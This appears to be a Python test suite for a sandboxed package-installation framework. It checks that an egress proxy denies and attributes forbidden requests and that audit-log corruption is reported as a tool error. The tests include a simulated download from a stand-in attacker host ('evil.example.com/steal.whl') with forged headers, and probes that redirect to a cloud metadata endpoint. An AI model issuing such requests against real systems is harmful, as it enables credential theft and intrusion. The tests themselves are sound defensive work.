"""Adversarial & synthetic end-to-end tests for Stage 2.1 v0.2.13 evidence integrity."""
from __future__ import annotations

import csv
import inspect
import json
import subprocess
import sys
import tempfile
import unittest
import urllib.error
import urllib.request
from datetime import datetime, timedelta, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))
sys.path.insert(0, str(ROOT / "scripts"))

import export_stage2_results
import run_stage2_host
import verify_layer_b_network_isolation
from stage2_framework import __version__
from stage2_framework.failure_classifier import FailureEvidence, classify_failure
from stage2_framework.host_runner import ContainerSandboxRunner
from stage2_framework.layer_b_proxy import start_layer_b_proxy
from stage2_framework.pipeline import run_target_in_environment
from stage2_framework.proxy_audit import (
    clear_active_context,
    event_matches_context,
    execution_audit_log_path,
    make_execution_context,
    read_proxy_audit_for_execution,
    write_active_context,
)
from stage2_framework.sandbox_runner import SandboxConfig


def _utc(offset_s: float = 0.0) -> str:
    return (datetime.now(timezone.utc) + timedelta(seconds=offset_s)).isoformat()


def _cfg(proxy_url: str | None = "http://127.0.0.1:18080/simple/") -> SandboxConfig:
    return SandboxConfig(
        backend="ephemeral_vm_docker",
        image_digest="sha256:" + "a" * 64,
        python_version="3.12",
        proxy_url=proxy_url,
        internal_network_name="stage2_internal_test" if proxy_url else None,
    )


def _target(tid: str = "t-1") -> dict:
    return {
        "target_id": tid,
        "canonical_name": "demo-pkg",
        "canonical_version": "1.0.0",
        "artifact_group": "wheel_only",
        "sampling_cell": "wheel_only|pure=true|req_py=false",
        "size_tier": "small",
        "design_weight": "1.0",
        "_artifact_filename": "demo_pkg-1.0.0-py3-none-any.whl",
        "_artifact_sha256": "b" * 64,
    }


class V0213EvidenceIntegrityTests(unittest.TestCase):
    # --- P0-1: Host-authoritative identity binding & zero cross-execution leakage ---
    def test_p0_1_real_proxy_binds_host_context_and_ignores_container_headers(self):
        with tempfile.TemporaryDirectory() as td:
            td_p = Path(td)
            audit_log = td_p / "proxy_audit.jsonl"
            audit_log.write_text("", encoding="utf-8")
            ctx_file = td_p / "active_context.json"
            srv, _th, port = start_layer_b_proxy(
                td_p / "cache", audit_log, host="127.0.0.1", port=0, context_file=ctx_file
            )
            try:
                def fake_exec(cmd, timeout):
                    # Container attempts to send a forbidden request AND forge headers
                    opener = urllib.request.build_opener(
                        urllib.request.ProxyHandler({"http": f"http://127.0.0.1:{port}"})
                    )
                    req = urllib.request.Request(
                        "http://evil.example.com/steal.whl",
                        headers={
                            "X-Stage2-Target-Id": "forged-other-target",
                            "X-Stage2-Execution-Id": "forged-exec",
                        },
                    )
                    try:
                        opener.open(req, timeout=3)
                    except urllib.error.HTTPError:
                        pass
                    return subprocess.CompletedProcess(cmd, 1, stdout="", stderr="403 from proxy")

                runner = ContainerSandboxRunner(
                    "docker",
                    td_p / "a",
                    td_p / "b",
                    site_base_dir=td_p / "sites",
                    exec_fn=fake_exec,
                    proxy_audit_log=audit_log,
                    proxy_context_file=ctx_file,
                    run_id="run-real-p01",
                )
                res = runner.run_stage("dependency_acquisition", _target("pkg-real"), _cfg())
                self.assertFalse(res.success)
                self.assertEqual(res.audit_status, "ok")
                self.assertEqual(len(res.network_denied_events), 1)
                self.assertIn("evil.example.com", res.network_denied_events[0])
                self.assertIn(res.execution_id, res.network_denied_events[0])

                # Verify context was deactivated after execution and raw JSONL has host identity
                self.assertFalse(json.loads(ctx_file.read_text(encoding="utf-8"))["active"])
                exec_log = execution_audit_log_path(audit_log.parent, res.execution_id)
                ev = json.loads(exec_log.read_text(encoding="utf-8").splitlines()[0])
                self.assertEqual(ev["run_id"], "run-real-p01")
                self.assertEqual(ev["target_id"], "pkg-real")
                self.assertEqual(ev["python_version"], "3.12")
                self.assertEqual(ev["stage"], "dependency_acquisition")
                self.assertEqual(ev["execution_id"], res.execution_id)

                # Subsequent target in same run must NOT inherit the previous denial!
                def fake_exec_clean(cmd, timeout):
                    return subprocess.CompletedProcess(cmd, 0, stdout="ok", stderr="")

                runner_clean = ContainerSandboxRunner(
                    "docker",
                    td_p / "a",
                    td_p / "b",
                    site_base_dir=td_p / "sites",
                    exec_fn=fake_exec_clean,
                    proxy_audit_log=audit_log,
                    proxy_context_file=ctx_file,
                    run_id="run-real-p01",
                )
                res2 = runner_clean.run_stage("dependency_acquisition", _target("pkg-innocent"), _cfg())
                self.assertTrue(res2.success)
                self.assertEqual(res2.network_denied_events, ())
            finally:
                srv.shutdown()
                srv.server_close()

    def test_p0_1_partial_identity_and_run_id_only_rejected(self):
        ctx = make_execution_context(
            run_id="run-1",
            target_id="t-1",
            python_version="3.12",
            stage="build_and_installation",
            execution_id="exec-1",
            window_start_utc=_utc(-5),
            window_end_utc=_utc(5),
        )
        run_only = {"action": "network_denied", "run_id": "run-1", "host": "evil.com", "utc": _utc()}
        missing_exec = {
            "action": "network_denied",
            "run_id": "run-1",
            "target_id": "t-1",
            "python_version": "3.12",
            "stage": "build_and_installation",
            "host": "evil.com",
            "utc": _utc(),
        }
        conflict_target = {
            "action": "network_denied",
            "execution_id": "exec-1",
            "run_id": "run-1",
            "target_id": "t-OTHER",
            "python_version": "3.12",
            "stage": "build_and_installation",
            "host": "evil.com",
            "utc": _utc(),
        }
        self.assertFalse(event_matches_context(run_only, ctx))
        self.assertFalse(event_matches_context(missing_exec, ctx))
        self.assertFalse(event_matches_context(conflict_target, ctx))

        with tempfile.TemporaryDirectory() as td:
            log = Path(td) / "proxy_audit.jsonl"
            log.write_text(
                "\n".join(json.dumps(x) for x in (run_only, missing_exec, conflict_target)) + "\n",
                encoding="utf-8",
            )
            res = read_proxy_audit_for_execution(log, ctx)
            self.assertEqual(res.matched_events, ())
            self.assertEqual(res.status, "identity_mismatch")
            self.assertTrue(res.is_integrity_error)

    # --- P0-2: Audit integrity errors propagate to measurement_tool_error, never package failure ---
    def test_p0_2_missing_truncated_malformed_audit_marks_measurement_tool_error(self):
        with tempfile.TemporaryDirectory() as td:
            td_p = Path(td)
            trunc = td_p / "trunc.jsonl"
            trunc.write_bytes(b'{"action":"network_denied","host":"evil"')
            malformed = td_p / "malformed.jsonl"
            malformed.write_text("{bad json\n", encoding="utf-8")

            def fake_exec(cmd, timeout):
                return subprocess.CompletedProcess(cmd, 1, stdout="", stderr="some build error")

            for mode, expected_status in (
                ("missing", "missing"),
                ("truncated_or_corrupt", "truncated_or_corrupt"),
                ("malformed", "malformed"),
            ):
                exec_id = f"exec-p02-{mode}"
                audit_dir = td_p / f"audit_{mode}"
                audit_dir.mkdir(parents=True, exist_ok=True)
                def fake_exec_corrupt(cmd, timeout, _mode=mode, _audit_dir=audit_dir, _exec_id=exec_id):
                    elog = execution_audit_log_path(_audit_dir, _exec_id)
                    if _mode == "missing":
                        elog.unlink(missing_ok=True)
                    elif _mode == "truncated_or_corrupt":
                        elog.write_bytes(b'{"action":"network_denied","host":"evil"')
                    elif _mode == "malformed":
                        elog.write_text("{bad json\n", encoding="utf-8")
                    return subprocess.CompletedProcess(cmd, 1, stdout="", stderr="some build error")

                runner = ContainerSandboxRunner(
                    "docker",
                    td_p / "a",
                    td_p / "b",
                    site_base_dir=td_p / "sites",
                    exec_fn=fake_exec_corrupt,
                    proxy_audit_dir=audit_dir,
                    execution_id_factory=lambda _eid=exec_id: _eid,
                    run_id="run-p02",
                )
                res = runner.run_stage("dependency_acquisition", _target(), _cfg())
                self.assertFalse(res.success)
                self.assertEqual(res.audit_status, expected_status)
                self.assertTrue(res.measurement_tool_error)
                cat, _ = classify_failure(
                    FailureEvidence(
                        stage="dependency_acquisition",
                        exit_code=res.exit_code,
                        stderr=res.stderr,
                        network_denied_events=res.network_denied_events,
                        measurement_tool_error=res.measurement_tool_error,
                        measurement_tool_error_reason=res.measurement_tool_error_reason,
                    )
                )
                self.assertEqual(cat, "measurement_tool_error")

    def test_p0_2_normal_empty_audit_log_is_not_error(self):
        with tempfile.TemporaryDirectory() as td:
            td_p = Path(td)
            empty_log = td_p / "proxy_audit.jsonl"
            empty_log.write_text("", encoding="utf-8")

            def fake_exec(cmd, timeout):
                return subprocess.CompletedProcess(cmd, 0, stdout="ok", stderr="")

            runner = ContainerSandboxRunner(
                "docker", td_p / "a", td_p / "b", site_base_dir=td_p / "sites",
                exec_fn=fake_exec, proxy_audit_log=empty_log, run_id="run-empty",
            )
            res = runner.run_stage("compatibility_inspection", _target(), _cfg())
            self.assertTrue(res.success)
            self.assertEqual(res.audit_status, "empty")
            self.assertFalse(res.measurement_tool_error)

    # --- P1-1: Redirect probe & block-mechanism distinction in verify_layer_b_network_isolation.py ---
    def test_p1_1_network_isolation_script_contains_redirect_and_mechanism_probes(self):
        src = inspect.getsource(verify_layer_b_network_isolation.verify_isolation_against_proxy)
        for token in (
            "/redir-evil-302",
            "/redir-metadata-302",
            "/redir-https-evil-301",
            "http://evil.example.com/redir-payload.whl",
            "http://169.254.169.254/latest/meta-data/",
            "connection_refused",
            "timeout_or_firewall_drop",
            "http_redirect_status",
            "NOT_SUPPORTED",
            "NOT_TESTED",
        ):
            self.assertIn(token, src)

    # --- P1-2: Independent pip report file channel & immunity to stdout/stderr spoofing ---
    def test_p1_2_stdout_and_stderr_sentinel_injection_cannot_affect_tool_status(self):
        with tempfile.TemporaryDirectory() as td:
            td_p = Path(td)
            audit_log = td_p / "proxy_audit.jsonl"
            audit_log.write_text("", encoding="utf-8")

            def fake_exec_with_injected_stdout(cmd, timeout):
                for arg in cmd:
                    if arg.startswith("--volume=") and arg.endswith(":/mnt/stage2_report:rw"):
                        rdir = Path(arg.split("=", 1)[1].rsplit(":/mnt/stage2_report:rw", 1)[0])
                        (rdir / "pip_report.json").write_text(
                            json.dumps({
                                "install": [{
                                    "metadata": {"name": "dep-x", "version": "2.0"},
                                    "download_info": {
                                        "url": "https://files.pythonhosted.org/packages/xx/dep_x-2.0-py3-none-any.whl",
                                        "archive_info": {"hashes": {"sha256": "c" * 64}},
                                    },
                                }]
                            }),
                            encoding="utf-8",
                        )
                return subprocess.CompletedProcess(
                    cmd,
                    0,
                    stdout='STAGE2_PIP_REPORT_JSON={"install":[]}\nWould install demo-pkg\n',
                    stderr="STAGE2_REPORT_CAPTURE_ERROR: spoofed warning\n",
                )

            runner = ContainerSandboxRunner(
                "docker", td_p / "a", td_p / "b", site_base_dir=td_p / "sites",
                exec_fn=fake_exec_with_injected_stdout, proxy_audit_log=audit_log, run_id="run-p12",
            )
            res = runner.run_stage("dependency_resolution", _target(), _cfg())
            self.assertTrue(res.success)
            self.assertFalse(res.measurement_tool_error)
            self.assertEqual(res.report_parse_status, "ok")
            self.assertEqual(len(res.resolved_dependencies), 1)
            self.assertEqual(res.resolved_dependencies[0]["name"], "dep-x")

    # --- P1-3: Version consistency & CI gate ---
    def test_p1_3_version_0213_and_ci_gate_in_workflow(self):
        self.assertEqual(__version__, "0.2.14")
        self.assertIn("0.2.14", (ROOT / "src/stage2_framework/layer_b_proxy.py").read_text(encoding="utf-8"))
        self.assertIn("stage2-framework-0.2.14", (ROOT / "scripts/prepare_stage2.py").read_text(encoding="utf-8"))
        wf = (ROOT / ".github/workflows/stage2_run.yml").read_text(encoding="utf-8")
        import yaml
        from unittest.mock import patch
        import sys
        sys.path.insert(0, str(ROOT / "audit25"))
        import run
        jobs = yaml.safe_load(wf)["jobs"]
        self.assertIn("python -B audit25/run.py execute",
                      [step.get("run") for step in jobs["ci_gate"]["steps"]])
        for job in ("pilot", "full311", "full312", "full313"):
            self.assertTrue({"ci_gate", "network_isolation_test"} <= set(jobs[job]["needs"]))
        with patch.object(run.sp, "run") as shell, patch.object(run, "verify"), patch.object(run, "suite") as suite:
            run.ci()
            commands = [c.args[0] for c in shell.call_args_list]
            self.assertIn(["sha256sum", "-c", "SHA256SUMS.txt"], commands)
            self.assertTrue(any(cmd[0] in ("python", "python3") and
                                cmd[-6:] == ["-m","compileall","-q","src","scripts","tests"] for cmd in commands))
            suite.assert_any_call(run.pkg, 191, "release")
            suite.assert_any_call(ROOT, 108, "repository")
        with patch.object(run, "command", return_value="wrong") as git:
            with self.assertRaises(ValueError), patch.dict(run.env, GITHUB_SHA="expected"):
                run.identity("ci_gate")
            git.assert_called_once_with("git", "rev-parse", "HEAD")

    # --- P2-1: Pilot 12-target guardrail ---
    def test_p2_1_pilot_guardrail_rejects_wrong_counts_duplicates_and_audit_mismatch(self):
        valid_rows = [
            {
                "target_id": f"t-{i}",
                "selection_order": str(i),
                "sampling_cell": "wheel_only|pure=true|req_py=false",
                "size_tier": "small",
                "stable_hash": f"{i:064x}",
            }
            for i in range(1, 13)
        ]
        run_stage2_host.validate_pilot_selection_rows(valid_rows)
        with self.assertRaises(ValueError):
            run_stage2_host.validate_pilot_selection_rows(valid_rows[:11])
        with self.assertRaises(ValueError):
            run_stage2_host.validate_pilot_selection_rows(valid_rows + [valid_rows[0]])
        dup_rows = list(valid_rows)
        dup_rows[11] = dict(dup_rows[0])
        with self.assertRaises(ValueError):
            run_stage2_host.validate_pilot_selection_rows(dup_rows)

    # --- Synthetic End-to-End: 9-stage pipeline -> export CSV -> validate CSV ---
    def test_synthetic_end_to_end_pipeline_and_measurement_error_export(self):
        with tempfile.TemporaryDirectory() as td:
            td_p = Path(td)
            audit_log = td_p / "proxy_audit.jsonl"
            audit_log.write_text("", encoding="utf-8")
            ctx_file = td_p / "active_context.json"
            target = _target("t-e2e")
            art_sha = target["_artifact_sha256"]

            def fake_exec_ok(cmd, timeout):
                joined = " ".join(cmd)
                if "--report" in joined:
                    for arg in cmd:
                        if arg.startswith("--volume=") and arg.endswith(":/mnt/stage2_report:rw"):
                            rdir = Path(arg.split("=", 1)[1].rsplit(":/mnt/stage2_report:rw", 1)[0])
                            (rdir / "pip_report.json").write_text(json.dumps({"install": []}), encoding="utf-8")
                    return subprocess.CompletedProcess(cmd, 0, stdout="Would install demo-pkg\n", stderr="")
                if "INSTALLED_ARTIFACT_FILE" in joined:
                    return subprocess.CompletedProcess(cmd, 0, stdout=f"VERIFIED_ARTIFACT_SHA256={art_sha}\nINSTALLED_ARTIFACT_FILE=demo\n", stderr="")
                return subprocess.CompletedProcess(cmd, 0, stdout="ok", stderr="")

            runner_ok = ContainerSandboxRunner(
                "docker", td_p / "a", td_p / "b", site_base_dir=td_p / "sites",
                exec_fn=fake_exec_ok, proxy_audit_log=audit_log, proxy_context_file=ctx_file, run_id="run-e2e",
            )
            res_ok = run_target_in_environment(target, _cfg(), runner_ok, target["_artifact_filename"], art_sha, offline_cache_files={})
            self.assertEqual(res_ok["overall_status"], "installed_verified")

            # Corrupt execution audit log mid-run -> measurement_tool_error -> export install=not_started
            def fake_exec_corrupt_e2e(cmd, timeout):
                res_proc = fake_exec_ok(cmd, timeout)
                ctx_data = json.loads(ctx_file.read_text(encoding="utf-8"))
                elog = execution_audit_log_path(td_p, ctx_data["execution_id"])
                elog.write_bytes(b'{"action":"network_denied"')
                return res_proc

            runner_corrupt = ContainerSandboxRunner(
                "docker", td_p / "a", td_p / "b", site_base_dir=td_p / "sites",
                exec_fn=fake_exec_corrupt_e2e, proxy_audit_log=audit_log, proxy_audit_dir=td_p, proxy_context_file=ctx_file, run_id="run-e2e",
            )
            res_err = run_target_in_environment(_target("t-corrupt"), _cfg(), runner_corrupt, target["_artifact_filename"], art_sha, offline_cache_files={})
            self.assertEqual(res_err["overall_status"], "failed")
            self.assertEqual(res_err["failure_category"], "measurement_tool_error")

            csv_path = td_p / "out.csv"
            rows = [
                export_stage2_results.convert_record(res_ok, "1" * 64, "linux-x86_64-glibc-container"),
                export_stage2_results.convert_record(res_err, "1" * 64, "linux-x86_64-glibc-container"),
            ]
            self.assertEqual(rows[0]["install"], "success")
            self.assertEqual(rows[1]["install"], "not_started")
            self.assertEqual(rows[1]["end_to_end_verified"], "not_started")
            with csv_path.open("w", encoding="utf-8-sig", newline="") as f:
                w = csv.DictWriter(f, fieldnames=export_stage2_results.CSV_FIELDS)
                w.writeheader()
                w.writerows(rows)
            vproc = subprocess.run(
                [sys.executable, str(ROOT / "scripts/validate_stage2_results.py"), "--results", str(csv_path)],
                capture_output=True, text=True, check=False,
            )
            self.assertEqual(vproc.returncode, 0, vproc.stderr)


if __name__ == "__main__":
    unittest.main()
